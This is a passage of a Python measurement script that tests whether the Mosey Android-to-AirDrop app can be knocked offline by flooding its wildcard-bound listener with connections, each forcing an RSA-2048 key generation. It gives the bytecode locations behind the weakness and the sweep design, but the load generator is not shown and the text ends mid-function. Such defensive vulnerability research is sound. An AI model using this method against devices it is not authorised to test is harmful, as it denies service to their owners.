#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Measure whether Mosey's per-connection RSA key generation makes its accept
path a denial-of-service surface, and whether the failure is head-of-line
blocking rather than CPU exhaustion.

Mosey (Android to Apple AirDrop interoperability, package
``com.google.android.mosey``) generates a fresh RSA-2048 key pair for every
accepted TCP connection. It does this synchronously, on a single-threaded NIO
selector loop, before it has read a single byte from the socket and before the
user has consented to anything.

METHOD
    The static reading the experiment sets out to test, from the bytecode:

      * ``Lctn;->c`` is the selector pump. Instruction 51 calls
        ``ServerSocketChannel.accept()``, instruction 62 constructs the
        connection object, and instruction 72 calls ``Lbqy;->b`` inline, still
        inside the selected-keys loop. Nothing is handed to a worker pool.
      * ``Lbqy;->b`` instructions 7 to 13 are
        ``KeyPairGenerator.getInstance("RSA")``, ``initialize(2048)``,
        ``generateKeyPair()``. That is the expensive operation.
      * ``Ln;->run()`` binds the listener with ``new InetSocketAddress(0)``,
        the wildcard address, so the socket is reachable from every interface
        the handset has up, not only from the AWDL link it is meant for.

    The published anchor for the cost is KeyDroid (PoPETs 2026), which
    measured software-backed RSA-2048 key generation at 0.21 s on a Pixel 8
    over 100 iterations. That much blocking work per connection implies a
    serving capacity of about 1 / 0.21 = 4.8 connections per second and no
    more, however many cores the handset has.

    The claim under test is head-of-line blocking, not CPU exhaustion, and it
    is decomposed into four predictions the script measures separately:

      H1. One thread saturates, approaching 100 per cent of one core, while
          the other cores stay idle. Total process CPU stays close to that one
          thread rather than climbing towards cores x 100 per cent.
      H2. The kernel accept queue for the listening socket backs up, because
          the kernel completes TCP handshakes far faster than user space
          accepts them.
      H3. Legitimate work stalls. A well-behaved client that opens a
          connection and speaks TLS waits behind the queue and eventually
          times out.
      H4. The knee sits at four to five connections per second and is
          independent of payload size. This script sends zero payload bytes,
          so any knee it finds is payload-independent by construction.

    The run has six stages: preflight, a falsifier, an idle baseline, an idle
    probe check, the load sweep, and the conclusion. The falsifier comes
    second and stops the run outright if there is no listening socket to
    load, so that a run against a handset with nothing listening is reported
    as "nothing about Mosey was tested" rather than as a negative result. For
    the same reason a run that finds the socket but can send nothing to it
    stops with a ``transport`` reason rather than reporting a clean negative.

    Per-thread CPU comes from ``/proc/<pid>/task/*/stat`` over adb, sampled at
    ``--sample-hz``; the accept-queue depth comes from the ``Recv-Q`` column of
    ``/proc/net/tcp`` for the listening socket. Both are read through the same
    debug cable that the transport may also be using, so above
    ``HEAVY_THREAD_COUNT`` threads the per-thread enumeration is thinned to
    stop the sampler saturating the channel it is measuring over.

SAFETY
    This is a denial-of-service experiment. The target application stops
    serving while the sweep runs and the handset warms up. Run it only
    against a device you own or have written authorisation to test.

    Every measurement reported in the paper was taken against the authors'
    own devices, in a room the authors control. No third party's device was
    ever a target.

    The sweep offers connections and no payload bytes, which is the point of
    the design as well as a limit on its reach: there is no request, no
    credential and no file. ``--dry-run`` performs the preflight and the
    falsifier and offers no load at all, and is the right first command
    against any handset.

REQUIREMENTS
    Python 3.7 or later, standard library only. ``adb`` on the host PATH, and
    an Android handset attached with USB debugging authorised. Root on the
    handset for ``su -c 'ss -ltnp'``, which is how the listening socket is
    attributed to a process; there is a non-root fallback that loses the
    attribution. An Apple device the operator owns, to open the sharing
    socket in the first place.

    ``--self-test`` needs none of the above: no handset, no network, no root.

USAGE
    The whole experiment, about eight minutes, which fits inside the ten
    minutes Android allows "Receiving: Everyone" to stay on:

        python3 dos_test.py

    Preflight and falsifier only, offering no load:

        python3 dos_test.py --dry-run

    The built-in checks, with no handset attached:

        python3 dos_test.py --self-test

    A fully specified run:

        python3 dos_test.py --rates 1,2,4,8,16 --duration 45 --baseline 30 \\
            --recovery 30 --sample-hz 2 --package com.google.android.mosey \\
            --serial <adb serial> --transport auto --target host:port \\
            --outdir ./out --connect-timeout 2 --eof-grace 1

OUTPUT
    A timestamped directory ``mosey_dos_<...>`` under ``--outdir``, zipped
    beside itself unless ``--no-zip`` is given. It holds ``transcript.log``
    (every line printed, stdout and stderr both, timestamped and tagged),
    the per-sample CSV of thread CPU and queue depth, the per-rate summary
    table, the probe table, and the conclusion.

    Every number the run learns is written to a file rather than left on the
    terminal, so the terminal is a courtesy and does not need reading.

    Exit status is EXIT_OK (0) for a completed run, EXIT_PREFLIGHT (2) where
    the run could not start because adb, the device or the package is
    missing, EXIT_FALSIFIED (3) where preflight succeeded but there is no
    socket to load, and EXIT_INTERRUPTED (4) where the handset disappeared or
    the operator pressed Ctrl-C. A run that stops early still writes its
    output directory and summary.
"""

from __future__ import annotations

import argparse
import errno
import os
import re
import shutil
import selectors
import socket
import struct
import subprocess
import sys
import threading
import time
import traceback
import zipfile
from datetime import datetime

# ---------------------------------------------------------------------------
# Constants. Everything tunable lives here or on the command line. Nothing in
# the body of the script hard-codes a magic number.
# ---------------------------------------------------------------------------

MOSEY_PACKAGE = "com.google.android.mosey"

# KeyDroid, PoPETs 2026: software-backed RSA-2048 keygen on a Pixel 8, mean of
# 100 iterations. This is the published anchor the whole prediction rests on.
KEYDROID_RSA2048_SECONDS = 0.21
PREDICTED_CAPACITY_CPS = 1.0 / KEYDROID_RSA2048_SECONDS  # about 4.76 conn/s

# Offered connections per second.
#
# Changed on 10 August, for two reasons found in that run.
#
# The doubling ladder gave the knee a resolution of a factor of two: 4 was
# served and 8 was not, and that is all it could say. These rates bisect that
# interval instead, so the knee comes out to the nearest connection per second.
#
# The old top rates, 16 to 64, produced nothing usable anyway. At 16 the
# diagnostic channel drowned and the run went blind; 32 and 64 were never
# measured at all. Their only function was to show a collapse that the accept
# queue already shows at 8. Dropping them also brings the whole sweep inside
# the ten minutes that Android allows "Receiving: Everyone" to stay on, which
# is what cut the 10 August run short.
DEFAULT_RATES = [1, 2, 4, 5, 6, 7, 8]
# Seven rates at 45 s plus 20 s recovery, after a 30 s baseline, is 8 minutes
# 5 seconds. That has to stay under ten minutes: Android reverts "Receiving:
# Everyone" to contacts only after ten, and on 10 August the listener vanished
# at about that point and the run recorded it as damage we had caused.
DEFAULT_DURATION_S = 45.0                 # load time at each rate
DEFAULT_BASELINE_S = 30.0                 # idle sampling before the sweep
DEFAULT_RECOVERY_S = 20.0                 # idle between rates, phone recovers
# Twice a second. The 10 August drain took six samples end to end at 1 Hz, so
# the service rate carried about 20 per cent quantisation error and was quoted
# to three significant figures.
DEFAULT_SAMPLE_HZ = 2.0                   # /proc sampling rate

DEFAULT_CONNECT_TIMEOUT_S = 5.0   # a TCP connect that takes longer is a timeout
DEFAULT_EOF_GRACE_S = 0.25        # watch for an immediate close after connect
# A connection closed within this long of connecting cannot have been serviced:
# servicing it means generating an RSA-2048 key, which KeyDroid measured at
# 210 ms. So a close this fast is a refusal wearing a disguise, whereas a close
# after longer than this is the app having accepted, done its work, and hung up
# because we sent it no request. The two must not be counted the same way.
EOF_FAST_S = 0.05
# A drain measurement needs a queue with something in it. Timing one or two
# connections clearing tells you nothing except how the sampler's one-second
# grid happened to line up, so shallow queues are discarded rather than
# reported as if they were rates.
MIN_DRAIN_QUEUE = 5
DEFAULT_MAX_INFLIGHT = 400        # local file-descriptor safety valve
DEFAULT_PROBE_INTERVAL_S = 2.0    # the "legitimate client" probe cadence
DEFAULT_PROBE_TIMEOUT_S = 10.0    # how long the probe waits for a first byte

ADB_TIMEOUT_S = 20.0              # per adb invocation
CLK_TCK_FALLBACK = 100            # every Android kernel in practice

# Thread-CPU thresholds used by the conclusion logic.
SATURATED_THREAD_PCT = 85.0       # "this thread is pinned"
BUSY_THREAD_PCT = 50.0            # the "threads above 50 per cent" column
CONCENTRATION_RATIO = 0.70        # busiest / total, above which work is in one thread
KEEPING_UP_RATIO = 0.90           # achieved >= 0.90 * offered means "keeping up"

# Strings adb prints when the phone has gone away mid-run.
DEVICE_LOST_MARKERS = (
    "device not found",
    "no devices/emulators found",
    "device offline",
    "device still connecting",
    "error: closed",
    "protocol fault",
    "device unauthorized",
    "adb: device",
)

EXIT_OK = 0
EXIT_PREFLIGHT = 2       # could not even start: no adb, no device, no package
EXIT_FALSIFIED = 3       # preflight fine, but there is no socket to attack
# Above this many threads, per-thread enumeration is thinned so the sampler
# does not saturate the very channel it is measuring over. Measured on
# 10 August: 58 threads idle, 853 under load, 2,239 at the last reading.
HEAVY_THREAD_COUNT = 600
TASK_SAMPLE_EVERY = 5
EXIT_INTERRUPTED = 4     # phone vanished or operator pressed Ctrl-C


# ---------------------------------------------------------------------------
# Transcript. Everything printed to stdout or stderr is duplicated, with a
# timestamp, into transcript.log. The operator should never need to read the
# terminal; the terminal is a courtesy.
# ---------------------------------------------------------------------------


class Tee:
    """Write-through stream that copies to the console and the transcript.

    Lines are buffered so that a timestamp is prepended once per line rather
    than once per write() call, which matters because print() emits the text
    and the newline separately.
    """

    def __init__(self, console, fh, lock, tag):
        """Wrap one console stream and the shared transcript file.

        Args:
            console: the real stream, normally sys.stdout or sys.stderr.
            fh: the open transcript file, shared with the other Tee.
            lock: the lock shared with the other Tee, so that interleaved
                writes from two streams cannot split a line.
            tag: the marker recorded against each line, so that stderr can be
                told from stdout when the transcript is read back.
        """
        self.console = console
        self.fh = fh
        self.lock = lock
        self.tag = tag
        self._buf = ""

    def write(self, data):
        """Copy one write to the console and buffer it for the transcript.

        Args:
            data: the text written. Coerced to str, because a caller may hand
                a stream anything.

        Returns:
            None. Buffering to the next newline is what puts one timestamp on
            each line rather than one on each write, which matters because
            print emits the text and the newline separately.
        """
        if not isinstance(data, str):
            data = str(data)
        with self.lock:
            try:
                self.console.write(data)
                self.console.flush()
            except Exception:
                pass  # a broken console must never kill the experiment
            self._buf += data
            while "\n" in self._buf:
                line, self._buf = self._buf.split("\n", 1)
                stamp = datetime.now().strftime("%H:%M:%S")
                prefix = "" if self.tag == "out" else "[stderr] "
                self.fh.write("%s %s%s\n" % (stamp, prefix, line))
            self.fh.flush()
        return len(data)

    def flush(self):
        """Write any buffered partial line to the transcript and flush both.

        Called at the end of the run so that a trailing line with no newline
        still reaches the transcript rather than being lost.
        """
        with self.lock:
            try:
                self.console.flush()
            except Exception:
                pass
            if self._buf:
                self.fh.write(self._buf)
                self._buf = ""
            self.fh.flush()

    def isatty(self):
        """Report whether the underlying console is a terminal.

        Returns:
            True if the wrapped stream is a terminal, False if it is not or
            cannot say. The falsifier uses this to decide between prompting
            the operator and waiting ``--retry-wait`` seconds.
        """
        try:
            return self.console.isatty()
        except Exception:
            return False


def hr(char="-", width=78):
    """Print a horizontal rule.

    Args:
        char: the character to repeat. Default "-"; "=" marks a stage banner.
        width: the rule width in characters. Default 78, the transcript width.
    """
    print(char * width)


def section(title):
    """Print a numbered stage banner so the transcript reads like a lab book."""
    print("")
    hr("=")
    print(title)
    hr("=")


# ---------------------------------------------------------------------------
# adb plumbing.
# ---------------------------------------------------------------------------


class AdbMissing(Exception):
    """adb is not on PATH at all."""


class ProbeUnusable(Exception):
    """The probe could not get a response from an idle app, so it is not an
    instrument and the sweep would produce an uninterpretable result."""


class DeviceLost(Exception):
    """The phone stopped answering part-way through the run."""


class Adb:
    """Thin, defensive wrapper around the adb command line.

    Every call is time-limited, every failure is reported rather than raised
    unless it looks like the device has physically gone away, in which case
    DeviceLost is raised so the caller can wind the experiment up cleanly and
    still write out everything it learned before the cable fell out.
    """

    def __init__(self, serial=None, timeout=ADB_TIMEOUT_S, verbose=False):
        """Locate adb and record how it should be invoked.

        Args:
            serial: the device serial to pass as ``-s``. Default None, which
                is correct only when exactly one device is attached.
            timeout: seconds allowed per adb invocation. Default ADB_TIMEOUT_S.
            verbose: echo each command as it is issued. Default False.
        """
        self.serial = serial
        self.timeout = timeout
        self.verbose = verbose
        self.exe = shutil.which("adb")
        self.su_available = None   # decided during preflight
        self.calls = 0
        self.failures = 0

    def _argv(self, args):
        """Build the full adb argument vector, inserting the serial if set.

        Args:
            args: the adb subcommand and its arguments.

        Returns:
            The complete argument list to hand to subprocess.
        """
        argv = [self.exe]
        if self.serial:
            argv += ["-s", self.serial]
        return argv + list(args)

    def raw(self, args, timeout=None, allow_fail=True):
        """Run adb with the given argument list. Returns (rc, stdout, stderr)."""
        if not self.exe:
            raise AdbMissing("adb not found on PATH")
        argv = self._argv(args)
        self.calls += 1
        if self.verbose:
            print("    $ " + " ".join(argv))
        try:
            proc = subprocess.run(
                argv,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                timeout=timeout or self.timeout,
            )
        except subprocess.TimeoutExpired:
            self.failures += 1
            return (None, "", "adb timed out after %.0fs" % (timeout or self.timeout))
        except FileNotFoundError:
            raise AdbMissing("adb disappeared from PATH mid-run")
        out = proc.stdout.decode("utf-8", "replace")
        err = proc.stderr.decode("utf-8", "replace")
        low = (err + out).lower()
        if any(m in low for m in DEVICE_LOST_MARKERS):
            self.failures += 1
            raise DeviceLost(err.strip() or out.strip() or "device lost")
        if proc.returncode != 0:
            self.failures += 1
            if not allow_fail:
                print("    adb %s failed rc=%d: %s" % (" ".join(args), proc.returncode, err.strip()))
        return (proc.returncode, out, err)

    def shell(self, cmd, timeout=None):
        """Run a shell command on the device. cmd is a single string, run by
        the device's own shell, so globs expand on the phone (which is what we
        want for /proc/<pid>/task/*/stat)."""
        return self.raw(["shell", cmd], timeout=timeout)

    def shell_out(self, cmd, timeout=None):
        """Run a device shell command and return only its stdout.

        Args:
            cmd: the command line to run on the handset.
            timeout: seconds to allow. Default None, meaning the instance
                timeout.

        Returns:
            The command's stdout. For callers that treat any output as the
            answer and have no use for the status.
        """
        rc, out, err = self.shell(cmd, timeout=timeout)
        return out

    def su(self, cmd, timeout=None):
        """Run a command as root. Returns (rc, stdout, stderr).

        Not every research phone is rooted, and that must not be fatal: the
        falsifier has non-root fallbacks. su itself is quoted so that the
        device shell hands the whole thing to su as one argument.
        """
        quoted = "'" + cmd.replace("'", "'\\''") + "'"
        return self.shell("su -c %s" % quoted, timeout=timeout)

    def getprop(self, name):
        """Read one Android system property.

        Args:
            name: the property name, for example ``ro.build.version.release``.

        Returns:
            The property value with surrounding whitespace stripped, or the
            empty string if it is unset or could not be read.
        """
        rc, out, err = self.shell("getprop %s" % name)
        return out.strip()


# ---------------------------------------------------------------------------
# Pure parsing helpers. These are separated out precisely so that --self-test
# can exercise them against synthetic input with no phone in the room.
# ---------------------------------------------------------------------------


def parse_proc_stat_line(line):
    """Parse one line of /proc/<pid>/stat or /proc/<pid>/task/<tid>/stat.

    Accepts both a bare stat line and a grep -H prefixed one, i.e. both

        1234 (Binder:1234_2) S 1 1234 0 ...
        /proc/9130/task/9147/stat:9147 (mosey.nio) S 1 9130 0 ...

    Field 2 (comm) is the reason this needs care: it is wrapped in parentheses
    and may itself contain spaces and parentheses, so it cannot be split on
    whitespace. Everything after the LAST ')' is positional, and the fields we
    want are 14 (utime) and 15 (stime), both in clock ticks, plus 20
    (num_threads) and 39 (processor, the CPU this task last ran on) which we
    use as supporting evidence for the "other cores are idle" claim.

    Returns a dict, or None if the line is not a stat line.
    """
    if not line or "(" not in line or ")" not in line:
        return None
    head, _, rest_all = line.partition("(")
    comm, _, rest = rest_all.rpartition(")")
    fields = rest.split()
    if len(fields) < 13:
        return None
    # head is either "1234 " or "/proc/9130/task/9147/stat:9147 ". Splitting on
    # ':' and taking the last token copes with both, since a /proc path has no
    # other colon in it.
    tid_token = head.strip().split(":")[-1].strip()
    try:
        tid = int(tid_token)
    except ValueError:
        return None
    try:
        utime = int(fields[14 - 3])
        stime = int(fields[15 - 3])
    except (IndexError, ValueError):
        return None
    num_threads = None
    processor = None
    try:
        num_threads = int(fields[20 - 3])
    except (IndexError, ValueError):
        pass
    try:
        processor = int(fields[39 - 3])
    except (IndexError, ValueError):
        pass
    starttime = None
    try:
        # Field 22, in clock ticks since boot. It changes if and only if the
        # process is replaced, so it is the way to prove the app under test is
        # the same one throughout, or to prove it was restarted.
        starttime = int(fields[22 - 3])
    except (IndexError, ValueError):
        pass
    path = None
    if head.strip().startswith("/"):
        path = head.strip().rsplit(":", 1)[0]
    return {
        "tid": tid,
        "comm": comm,
        "utime": utime,
        "stime": stime,
        "ticks": utime + stime,
        "num_threads": num_threads,
        "processor": processor,
        "starttime": starttime,
        "path": path,
    }


def parse_proc_stat_cpus(text):
    """Parse the cpu lines of /proc/stat into {name: {total, idle}}.

    Line shape: `cpu0 12345 67 8901 234567 ...`, all in clock ticks since boot,
    the fourth number being idle and the fifth iowait. The aggregate line is
    named `cpu`. Anything unparseable is skipped rather than raising, because a
    single malformed line must not cost a whole sample.
    """
    out = {}
    for line in (text or "").splitlines():
        f = line.split()
        if len(f) < 5 or not f[0].startswith("cpu"):
            continue
        try:
            vals = [int(x) for x in f[1:]]
        except ValueError:
            continue
        idle = vals[3] + (vals[4] if len(vals) > 4 else 0)
        out[f[0]] = {"total": sum(vals), "idle": idle}
    return out


def parse_task_block(text):
    """Parse a whole block of task stat lines into {tid: parsed}."""
    tasks = {}
    for line in text.splitlines():
        rec = parse_proc_stat_line(line.strip())
        if rec:
            tasks[rec["tid"]] = rec
    return tasks


def cpu_percent(prev_ticks, cur_ticks, elapsed_s, clk_tck):
    """Convert a tick delta into per cent of one core.

    100 per cent means one core fully busy. A process may exceed 100 per cent
    if it is genuinely parallel; a single thread cannot. That asymmetry is the
    whole point of H1.
    """
    if elapsed_s <= 0 or clk_tck <= 0:
        return 0.0
    delta = cur_ticks - prev_ticks
    if delta < 0:
        return 0.0  # tid reused or counter reset
    return 100.0 * (delta / float(clk_tck)) / elapsed_s


def parse_ss_listening(text, want_pids=None):
    """Parse `ss -ltnp` (or `ss -ltn`) output into listening socket records.

    Returns a list of dicts with keys: local, port, wildcard, recvq, sendq,
    users, pids. `wildcard` answers the question that matters for reachability:
    is this socket bound to 0.0.0.0 / [::] / *, which is what
    `new InetSocketAddress(0)` in Ln;->run() produces, or is it pinned to one
    interface address?
    """
    out = []
    for line in text.splitlines():
        s = line.strip()
        if not s or s.lower().startswith("state") or s.startswith("Netid"):
            continue
        parts = s.split()
        # Two shapes exist in the wild: with and without a leading Netid column.
        if parts[0] in ("tcp", "tcp6") and len(parts) >= 6:
            parts = parts[1:]
        if not parts or parts[0].upper() != "LISTEN":
            continue
        if len(parts) < 4:
            continue
        try:
            recvq = int(parts[1])
            sendq = int(parts[2])
        except ValueError:
            recvq, sendq = None, None
        local = parts[3]
        # Split host:port with IPv6 brackets in mind.
        if local.startswith("["):
            host, _, port_s = local.rpartition("]:")
            host = host.lstrip("[")
        else:
            host, _, port_s = local.rpartition(":")
        try:
            port = int(port_s)
        except ValueError:
            continue
        wildcard = host in ("0.0.0.0", "*", "::", "", "[::]")
        users = ""
        pids = []
        m = re.search(r"users:\((.*)\)\s*$", s)
        if m:
            users = m.group(0)
            pids = [int(p) for p in re.findall(r"pid=(\d+)", users)]
        if want_pids is not None and pids and not (set(pids) & set(want_pids)):
            continue
        out.append({
            "local": local,
            "host": host,
            "port": port,
            "wildcard": wildcard,
            "recvq": recvq,
            "sendq": sendq,
            "users": users,
            "pids": pids,
        })
    return out


def attribute_sockets(all_socks, pids, package):
    """Keep only the listening sockets that can be PROVEN to belong to the app.

    This is deliberately strict. If attribution fails we would rather report
    "nothing found" and stop than aim an hour of load at the adb daemon's own
    port 5037, or at whatever else the phone happens to be listening on, and
    then write a confident conclusion about the wrong socket.

    Proof is either the owning pid from `ss -p`, or the process name in the
    users column. The kernel truncates comm to 15 characters, so
    com.google.android.mosey appears as "d.android.mosey".
    """
    if pids:
        by_pid = [s for s in all_socks if set(s.get("pids") or []) & set(pids)]
        if by_pid:
            return by_pid
    tail = package[-15:]
    return [s for s in all_socks
            if "mosey" in (s.get("users") or "").lower()
            or tail in (s.get("users") or "")]


def parse_proc_net_tcp(text, uid_filter=None):
    """Parse /proc/net/tcp and /proc/net/tcp6 for LISTEN (state 0A) sockets.

    This is the no-root fallback for the falsifier. There is no process column,
    but there IS a uid column, and Android gives every app its own uid, so
    matching Mosey's uid attributes the socket just as firmly as `ss -p` does.
    """
    out = []
    for line in text.splitlines():
        parts = line.split()
        if len(parts) < 10 or not parts[0].endswith(":"):
            continue
        local = parts[1]
        state = parts[3]
        if state.upper() != "0A":
            continue
        try:
            uid = int(parts[7])
        except ValueError:
            continue
        if uid_filter is not None and uid != uid_filter:
            continue
        hex_addr, _, hex_port = local.partition(":")
        try:
            port = int(hex_port, 16)
        except ValueError:
            continue
        wildcard = set(hex_addr) == {"0"}
        qs = parts[4].split(":")
        recvq = sendq = None
        if len(qs) == 2:
            try:
                sendq = int(qs[0], 16)   # tx_queue is the backlog max
                recvq = int(qs[1], 16)   # rx_queue is the current accept queue
            except ValueError:
                pass
        out.append({
            "hex_addr": hex_addr,
            "port": port,
            "wildcard": wildcard,
            "uid": uid,
            "recvq": recvq,
            "sendq": sendq,
        })
    return out


def parse_kv_files(text):
    """Parse `grep -H . /some/glob` output into {path: value}."""
    out = {}
    for line in text.splitlines():
        line = line.strip()
        if not line or ":" not in line:
            continue
        path, _, val = line.partition(":")
        if not path.startswith("/"):
            continue
        out[path] = val.strip()
    return out


def thermal_max_c(zone_values):
    """Reduce a {path: raw} map of thermal zones to (max_celsius, zone_path).

    Kernels report millidegrees almost universally, decidegrees occasionally,
    and plain degrees rarely. The magnitude heuristic below is the standard
    one; the raw values are preserved in the CSV so nobody has to trust it.
    """
    best = None
    best_path = ""
    for path, raw in zone_values.items():
        try:
            v = float(raw)
        except (TypeError, ValueError):
            continue
        if abs(v) > 1000:
            c = v / 1000.0
        elif abs(v) > 200:
            c = v / 10.0
        else:
            c = v
        if c < -50 or c > 150:
            continue  # obviously not a temperature, skip the zone
        if best is None or c > best:
            best = c
            best_path = path
    return (best, best_path)


def mean(values):
    """Arithmetic mean, ignoring missing readings.

    Args:
        values: an iterable that may contain None where a sample failed.

    Returns:
        The mean of the values that are present, or None if none are. A
        failed sample must not be read as a zero.
    """
    vals = [v for v in values if v is not None]
    if not vals:
        return None
    return sum(vals) / float(len(vals))


def fmt(value, spec="%.1f", dash="-"):
    """Format one table cell, showing a dash where there is no value.

    Args:
        value: the number to format, or None.
        spec: the printf-style format. Default "%.1f".
        dash: what to print for a missing value. Default "-", so that a
            missing reading is visibly different from a zero.

    Returns:
        The formatted cell. A value the format cannot accept falls back to
        str, so a table is never the thing that ends a run.
    """
    if value is None:
        return dash
    try:
        return spec % value
    except (TypeError, ValueError):
        return str(value)


# ---------------------------------------------------------------------------
# The summary table. Kept as a pure function of a list of row dicts so that
# --self-test can render synthetic rows and check the layout.
# ---------------------------------------------------------------------------

TABLE_COLUMNS = [
    # (header line 1, header line 2, width, key, formatter)
    ("offered", "conn/s", 8, "offered_rate", "%.0f"),
    ("achieved", "conn/s", 9, "achieved_rate", "%.2f"),
    ("busiest", "thread", 16, "busiest_comm", "%s"),
    ("busiest", "CPU%", 8, "busiest_cpu_pct", "%.1f"),
    ("process", "CPU%", 8, "proc_cpu_pct", "%.1f"),
    ("thr>50", "count", 7, "threads_over_50", "%.1f"),
    ("acceptQ", "max", 8, "accept_queue_max", "%.0f"),
    ("battery", "raw", 10, "battery_mean", "%.0f"),
    ("temp", "degC", 7, "temp_mean_c", "%.1f"),
]


def format_summary_table(rows):
    """Render the per-rate summary table as fixed-width plain text.

    One row per offered rate, in the order the sweep ran them. Any missing
    measurement renders as '-' rather than blowing up, because a phone that
    drops off the bus half way through must still produce a readable table.
    """
    h1 = "".join(("%*s" % (w, a)) for (a, b, w, k, f) in TABLE_COLUMNS)
    h2 = "".join(("%*s" % (w, b)) for (a, b, w, k, f) in TABLE_COLUMNS)
    width = sum(w for (a, b, w, k, f) in TABLE_COLUMNS)
    lines = [h1, h2, "-" * width]
    for row in rows:
        cells = []
        for (a, b, w, key, spec) in TABLE_COLUMNS:
            val = row.get(key)
            if val is None:
                cell = "-"
            elif spec == "%s":
                cell = str(val)[: w - 1]
            else:
                try:
                    cell = spec % val
                except (TypeError, ValueError):
                    cell = str(val)
            cells.append("%*s" % (w, cell))
        lines.append("".join(cells))
    return "\n".join(lines)


def format_probe_table(rows):
    """Second table: what happened to a well-behaved client during the load.

    This is the direct test of H3. The load generator itself cannot measure
    service rate, because the kernel completes a TCP handshake whether or not
    user space ever calls accept(). The probe can: it sends a TLS ClientHello
    and waits for the first response byte, which only arrives once Mosey's
    selector thread has actually got round to the connection.
    """
    cols = [
        ("offered", "conn/s", 8, "offered_rate", "%.0f"),
        ("service", "conn/s", 9, "served_rate", "%.2f"),
        ("queued", "at stop", 9, "drain_q0", "%.0f"),
        ("probes", "sent", 8, "probe_sent", "%.0f"),
        ("answered", "count", 9, "probe_ok", "%.0f"),
        ("timedout", "count", 9, "probe_timeout", "%.0f"),
        ("median", "ms", 9, "probe_p50_ms", "%.0f"),
        ("p95", "ms", 8, "probe_p95_ms", "%.0f"),
        ("worst", "ms", 8, "probe_max_ms", "%.0f"),
        ("recovery", "s", 10, "recovery_s", "%.1f"),
    ]
    h1 = "".join(("%*s" % (w, a)) for (a, b, w, k, f) in cols)
    h2 = "".join(("%*s" % (w, b)) for (a, b, w, k, f) in cols)
    width = sum(w for (a, b, w, k, f) in cols)
    lines = [h1, h2, "-" * width]
    for row in rows:
        cells = []
        for (a, b, w, key, spec) in cols:
            val = row.get(key)
            cell = "-" if val is None else (spec % val)
            cells.append("%*s" % (w, cell))
        lines.append("".join(cells))
    return "\n".join(lines)


def estimate_service_rate(load_samples, recovery_samples, extra_arrival_rate=0.0):
    """Measure how fast the application really accepts connections.

    This exists because a completed TCP handshake does NOT mean the application
    accepted anything. The kernel finishes the three-way handshake on the
    listener's behalf and parks the connection in the accept queue, up to the
    backlog limit. So the count of successful connect() calls tracks the
    offered rate long after the app has stopped coping, and reading it as
    "achieved" would flatter the app and hide the knee.

    The queue itself gives the honest number. When the load stops, the accept
    queue holds N connections that the app has not yet touched. The app then
    drains them at exactly its service rate, with no new arrivals to confuse
    matters. So:

        service rate = queue depth when the load stopped / time to reach zero

    That is a direct, kernel-observed measurement of the application's accept
    throughput, and it needs no instrumentation of the app at all.

    Two cases, because the queue does not always empty inside the window:
      full drain    the queue reaches zero. rate = q0 / time to zero. Most
                    accurate, so it is preferred.
      partial drain the queue is still falling when the window ends. The slope
                    of the fall is the service rate just as well, provided the
                    fall is big enough not to be sampling noise.

    extra_arrival_rate corrects for connections that arrive DURING the drain,
    which in this experiment means the probe. Those are served too, so leaving
    them out would understate the app's throughput by exactly that much.

    Returns (rate_per_second, q0, drain_seconds, complete). rate is None when
    the queue was too shallow to measure or did not fall enough. complete is
    True only when the queue was seen to reach zero, which proves arrivals had
    really stopped and makes that measurement the trustworthy kind.
    """
    with_q = [s for s in load_samples if s.get("accept_queue") is not None]
    if not with_q:
        return (None, None, None, False)
    q0 = with_q[-1]["accept_queue"]
    t0 = with_q[-1]["t_rel_s"]
    if not q0:
        return (None, q0, None, False)   # nothing was queued, so nothing to time
    rec = [s for s in recovery_samples if s.get("accept_queue") is not None]
    if not rec:
        return (None, q0, None, False)

    # Timing starts from the PEAK of the queue, which may be the moment the
    # load generator stopped or may be a second or two later. Connections
    # already in flight keep landing after the generator stops, so the queue
    # can hold flat or even rise briefly. Measuring through that tail would
    # count arrivals as if they were not happening and understate the service
    # rate badly. The peak is the moment arrivals actually ceased. Ties go to
    # the latest sample at the peak value, for the same reason.
    candidates = [with_q[-1]] + rec
    peak_i = max(range(len(candidates)),
                 key=lambda i: (candidates[i]["accept_queue"],
                                candidates[i]["t_rel_s"]))
    start = candidates[peak_i]
    q_start = start["accept_queue"]
    t_start = start["t_rel_s"]
    if q_start < MIN_DRAIN_QUEUE:
        return (None, q0, None, False)
    tail = candidates[peak_i + 1:]
    if not tail:
        return (None, q0, None, False)

    # Preferred: a complete drain to zero. Reaching zero proves that arrivals
    # had genuinely stopped, so the whole interval was pure service.
    for s in tail:
        if s["accept_queue"] == 0:
            drain = s["t_rel_s"] - t_start
            if drain > 0:
                return (q_start / drain + extra_arrival_rate, q0, drain, True)
            return (None, q0, None, False)
    # Fallback: the slope of a partial drain, if it fell far enough to trust.
    # Flagged incomplete, because stragglers from the load may still have been
    # arriving and would make this an underestimate.
    last = tail[-1]
    fell = q_start - last["accept_queue"]
    elapsed = last["t_rel_s"] - t_start
    if elapsed > 0 and fell >= 3 and fell >= 0.2 * q_start:
        return (fell / elapsed + extra_arrival_rate, q0, elapsed, False)
    return (None, q0, None, False)


def median(values):
    """True median: the mean of the middle two when the count is even.

    Nearest-rank percentile is fine for tail statistics but wrong for a central
    estimate over a handful of points, where Python's round-half-to-even would
    otherwise make the answer depend on which of two values happened to be
    first in the list.
    """
    vals = sorted(v for v in values if v is not None)
    if not vals:
        return None
    mid = len(vals) // 2
    if len(vals) % 2:
        return vals[mid]
    return (vals[mid - 1] + vals[mid]) / 2.0


def percentile(values, pct):
    """Nearest-rank percentile. No numpy in the standard library, and none needed."""
    vals = sorted(v for v in values if v is not None)
    if not vals:
        return None
    if len(vals) == 1:
        return vals[0]
    k = max(0, min(len(vals) - 1, int(round((pct / 100.0) * (len(vals) - 1)))))
    return vals[k]


# ---------------------------------------------------------------------------
# The conclusion. Pure function of the rows so it can be unit tested.
# ---------------------------------------------------------------------------


def derive_conclusion(rows, cores, notes=None):
    """Decide whether the head-of-line signature was observed, and where the knee is.

    The four things that must all be true for a positive result:

      C1  Some rate pins one thread at or above SATURATED_THREAD_PCT.
      C2  At that rate the busiest thread accounts for most of the process CPU
          (busiest / total >= CONCENTRATION_RATIO) and the count of threads
          above 50 per cent is small, on a device with more than one core.
          If it were CPU exhaustion, work would be spread across cores and the
          process total would climb towards cores x 100 per cent.
      C3  The achieved rate stops tracking the offered rate: there is a highest
          offered rate that is still kept up with, and above it the achieved
          rate flattens instead of rising.
      C4  The plateau is in the same place the published RSA cost predicts.

